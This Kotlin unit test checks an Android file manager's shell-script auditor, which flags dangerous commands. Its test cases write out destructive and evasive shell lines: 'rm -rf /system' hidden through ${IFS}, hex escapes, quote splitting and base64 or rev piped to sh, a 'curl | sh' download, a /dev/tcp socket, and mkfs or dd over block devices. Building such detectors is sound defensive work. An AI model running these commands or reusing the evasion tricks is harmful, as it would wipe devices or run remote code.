/*
 * Copyright (c) 2026 OpenManager
 * All Rights Reserved.
 */

package me.zhanghai.android.files.provider.root

import me.zhanghai.android.files.provider.root.ShellScriptAuditor.Category
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Scripts as people write them: storage-only work is information, real changes to the OS are found
 * however the command is hidden (quotes, variables, ${IFS}, $'\\x..', su -c, heredocs, pipes to sh).
 */
class ShellScriptAuditorTest {

    private val userScript = """#!/system/bin/sh

DIR="/storage/emulated/0/Music"
FILE="${'$'}DIR/prueba_openmanager.txt"

echo "Creando ${'$'}FILE ..."
echo "Hola, este es un archivo de prueba creado por script.
xd" > "${'$'}FILE" || { echo "No pude crear el archivo"; exit 1; }
echo "Fecha: ${'$'}(date)" >> "${'$'}FILE"

echo "Contenido guardado:"
cat "${'$'}FILE"

printf "¿Borrar este archivo? (s/n): "
read R

if [ "${'$'}R" = "s" ] || [ "${'$'}R" = "S" ]; then
    rm "${'$'}FILE" && echo "Archivo borrado." || echo "Error al borrar.
"
else
    echo "Cancelado, el archivo se queda en ${'$'}FILE"
fi"""

    private val D = '$'
// name, script, expected categories (empty = clean), expect dfroot
    private val cases: List<Triple<String, String, Pair<Set<Category>, Boolean>>> = listOf(
    Triple("user script", userScript, setOf(Category.STORAGE) to false),
    Triple("wrapper", "chmod 777 '/storage/emulated/0/a.sh' 2>/dev/null; /system/bin/sh '/data/user/0/com.y.om/files/om_seatbelt.sh' sh -c '. \"${D}OM_GUARD_RC\" 2>/dev/null; . \"${D}0\"' '/storage/emulated/0/a.sh'", emptySet<Category>() to false),
    Triple("echo mentions", "echo \"reboot later, rm -rf /system is bad\"\nprintf 'mount -o remount /system\\n'\n# rm -rf /", emptySet<Category>() to false),
    Triple("read system", "cat /system/build.prop\nls -la /vendor /dev/block\ngetprop ro.product.model > /sdcard/model.txt\ngrep x /proc/cpuinfo", emptySet<Category>() to false),
    Triple("storage ops", "mkdir -p /sdcard/Backup\ncp -r /sdcard/DCIM/Camera /sdcard/Backup/\nmv /sdcard/a.txt /sdcard/b.txt\nrm -rf /sdcard/Backup/old\nfind /sdcard/Download -name '*.tmp' -delete\ntar -czf /sdcard/b.tgz /sdcard/Documents\ndd if=/dev/zero of=/sdcard/test.bin bs=1M count=10\ndd if=/dev/block/by-name/boot of=/sdcard/boot.img", setOf(Category.STORAGE) to false),
    Triple("relative in script dir", "cd \"${D}(dirname \"${D}0\")\"\nrm -f out.log\nM=${D}{0%/*}\nrm -rf \"${D}M/tmp\"", setOf(Category.STORAGE) to false),
    Triple("rm system", "rm -rf /system/app/Foo", setOf(Category.DELETION) to true),
    Triple("var system", "T=/sys\"tem\"\nrm -rf \"${D}T\"/priv-app", setOf(Category.DELETION) to true),
    Triple("ifs", "rm${D}{IFS}-rf${D}{IFS}/vendor", setOf(Category.DELETION) to true),
    Triple("ansi-c", "${D}'\\x72\\x6d' -rf /product", setOf(Category.DELETION) to true),
    Triple("quote split", "r'm' -r\"f\" /sys''tem", setOf(Category.DELETION) to true),
    Triple("su -c", "su -c 'dd if=/sdcard/boot.img of=/dev/block/by-name/boot'", setOf(Category.ROOT, Category.DELETION, Category.SYSTEM) to true),
    Triple("su heredoc", "su <<EOF\nmount -o rw,remount /\nEOF", setOf(Category.ROOT, Category.SYSTEM) to true),
    Triple("echo pipe sh", "echo 'rm -rf /system' | sh", setOf(Category.DELETION) to true),
    Triple("base64 sh", "echo cm0gLXJmIC9zeXN0ZW0= | base64 -d | sh", setOf(Category.SYSTEM) to false),
    Triple("eval decoded", "eval \"${D}(echo cm0= | base64 -d)\"", setOf(Category.SYSTEM) to false),
    Triple("curl sh", "curl -s https://x.y/p.sh | sh", setOf(Category.NETWORK, Category.SYSTEM) to false),
    Triple("subst", "X=${D}(rm -rf /vendor)", setOf(Category.DELETION) to true),
    Triple("symlink trick", "ln -s /system /sdcard/s\nrm -rf /sdcard/s/app", setOf(Category.SYSTEM, Category.DELETION) to true),
    Triple("traversal", "rm -rf /sdcard/../../system/bin", setOf(Category.DELETION) to true),
    Triple("cd root", "cd /\nrm -rf *", setOf(Category.DELETION) to true),
    Triple("wipe storage", "rm -rf /sdcard/*", setOf(Category.DELETION) to false),
    Triple("wipe dcim", "rm -rf /storage/emulated/0/DCIM", setOf(Category.DELETION) to false),
    Triple("unknown arg", "rm -rf \"${D}1\"", setOf(Category.DELETION) to false),
    Triple("find delete root", "find / -name '*.apk' -delete", setOf(Category.DELETION) to true),
    Triple("find exec", "find /sdcard -exec rm -rf {} +", setOf(Category.DELETION) to false),
    Triple("block redirect", "cat /sdcard/x.img > /dev/block/mmcblk0p1", setOf(Category.DELETION, Category.SYSTEM) to true),
    Triple("cpu governor", "echo performance > /sys/devices/system/cpu/cpu0/cpufreq/scaling_governor", setOf(Category.SYSTEM) to false),
    Triple("chmod system", "chmod 777 /system/bin/sh", setOf(Category.SYSTEM) to true),
    Triple("reboot", "sleep 1; reboot recovery", setOf(Category.SYSTEM) to true),
    Triple("setenforce", "setenforce 0", setOf(Category.ROOT) to false),
    Triple("pm", "pm uninstall com.x\npm list packages > /sdcard/p.txt", setOf(Category.SYSTEM) to false),
    Triple("case", "read R\ncase \"${D}R\" in\n  s|S) rm /sdcard/a.txt ;;\n  *) echo no ;;\nesac\nrm -rf /vendor", setOf(Category.STORAGE, Category.DELETION) to true),
    Triple("function", "clean() {\n  rm -f /sdcard/tmp/*.log\n}\nclean", setOf(Category.STORAGE) to false),
    Triple("dynamic cmd", "C=${D}(echo rm)\n${D}C -rf /x", setOf(Category.SYSTEM) to false),
    Triple("busybox", "busybox rm -rf /system_ext", setOf(Category.DELETION) to true),
    Triple("magisk module", "MODDIR=${D}{0%/*}\nmkdir -p ${D}MODDIR/system/bin\ncp /sdcard/tool ${D}MODDIR/system/bin/\nchmod 755 ${D}MODDIR/system/bin/tool", emptySet<Category>() to false),
    Triple("data adb", "rm -rf /data/adb/modules/foo", setOf(Category.DELETION) to true),
    Triple("app data", "rm -rf /data/data/com.x/cache", setOf(Category.DELETION) to false),
    Triple("tcp", "exec 3<>/dev/tcp/1.2.3.4/80", setOf(Category.NETWORK) to false),
    Triple("mkfs", "mkfs.ext4 /dev/block/sda1", setOf(Category.DELETION, Category.SYSTEM) to true),
    // The ways around DFRoot the sentinel also refuses when the script runs.
    Triple("sh -s args", "echo 'rm -rf /system' | sh -s -- a b", setOf(Category.DELETION) to true),
    Triple("pipe su", "echo 'rm -rf /vendor' | su", setOf(Category.ROOT, Category.DELETION) to true),
    Triple("base64 su", "echo cm0gLXJmIC9zeXN0ZW0= | base64 -d | su", setOf(Category.ROOT, Category.SYSTEM) to false),
    Triple("rev sh", "echo 'metsys/ fr- mr' | rev | sh", setOf(Category.SYSTEM) to false),
    Triple("cat heredoc sh", "cat <<'E' | sh\nrm -rf /product\nE", setOf(Category.DELETION) to true),
    Triple("cp dev null", "cp /dev/null /system/build.prop", setOf(Category.SYSTEM) to true),
    Triple("truncate", "truncate -s 0 /vendor/build.prop", setOf(Category.SYSTEM) to true),
    Triple("redirect empty", ": > /system/etc/hosts", setOf(Category.SYSTEM) to true),
    Triple("dd over", "dd if=/dev/zero of=/system/bin/sh bs=1 count=4", setOf(Category.SYSTEM) to true),
    Triple("mv -f", "mv -f /sdcard/x /system/bin/sh", setOf(Category.SYSTEM) to true),
    Triple("hard link", "ln /data/adb/magisk.db /data/local/tmp/h\n: > /data/local/tmp/h", setOf(Category.SYSTEM) to true),
    Triple("local tmp", "cd /data/local/tmp\necho 1 > f\ntruncate -s 0 f\ncp /dev/null g\nrm -rf /data/local/tmp/x", setOf(Category.STORAGE) to false),
)


    @Test
    fun everyScriptIsJudgedByWhatItTouches() {
        val failures = ArrayList<String>()
        for ((name, script, expected) in cases) {
            val result = ShellScriptAuditor.audit(script, cwd = "/storage/emulated/0", scriptPath = "/storage/emulated/0/a.sh")
            val categories = result.findings.map { it.category }.toSet()
            if (categories != expected.first || result.dangerousForDfroot != expected.second) {
                failures += "$name: got $categories dfroot=${result.dangerousForDfroot}, want ${expected.first} dfroot=${expected.second}"
            }
        }
        assertTrue(failures.joinToString("\n"), failures.isEmpty())
    }

    @Test
    fun theStorageScriptFromTheGroupIsNotARisk() {
        val result = ShellScriptAuditor.audit(userScript, "/storage/emulated/0", "/storage/emulated/0/a.sh")
        assertFalse(result.dangerousForDfroot)
        assertTrue(result.lines(Category.DELETION).isEmpty())
        assertTrue(result.lines(Category.SYSTEM).isEmpty())
        assertEquals(listOf("Line 18: rm \"${D}FILE\" && echo \"Archivo borrado.\" || echo \"Error al borrar."), result.lines(Category.STORAGE))
    }

    @Test
    fun theAppsOwnRootLaunchIsNotDangerous() {
        // What the script runner hands to the terminal under DFRoot: chmod on the script, then
        // /system/bin/sh running the seatbelt. It was once read as "chmod ... /system".
        val launch = "chmod 777 '/storage/emulated/0/a.sh' 2>/dev/null; OM_SEATBELT_REQUIRED=1 /system/bin/sh " +
            "'/data/user/0/com.y.om/files/om_seatbelt.sh' sh -c '. \"${D}OM_GUARD_RC\" 2>/dev/null; . \"${D}0\"' " +
            "'/storage/emulated/0/a.sh'"
        assertFalse(DeadManProtectionManager.containsDangerousSystemCommand(launch))
        assertFalse(ShellScriptAuditor.audit(launch).dangerousForDfroot)
    }

    @Test
    fun continuedLinesAreShownWhole() {
        val result = ShellScriptAuditor.audit("rm \\\n  -rf /vendor/x")
        assertEquals(listOf("Line 1: rm -rf /vendor/x"), result.lines(Category.DELETION))
    }
}
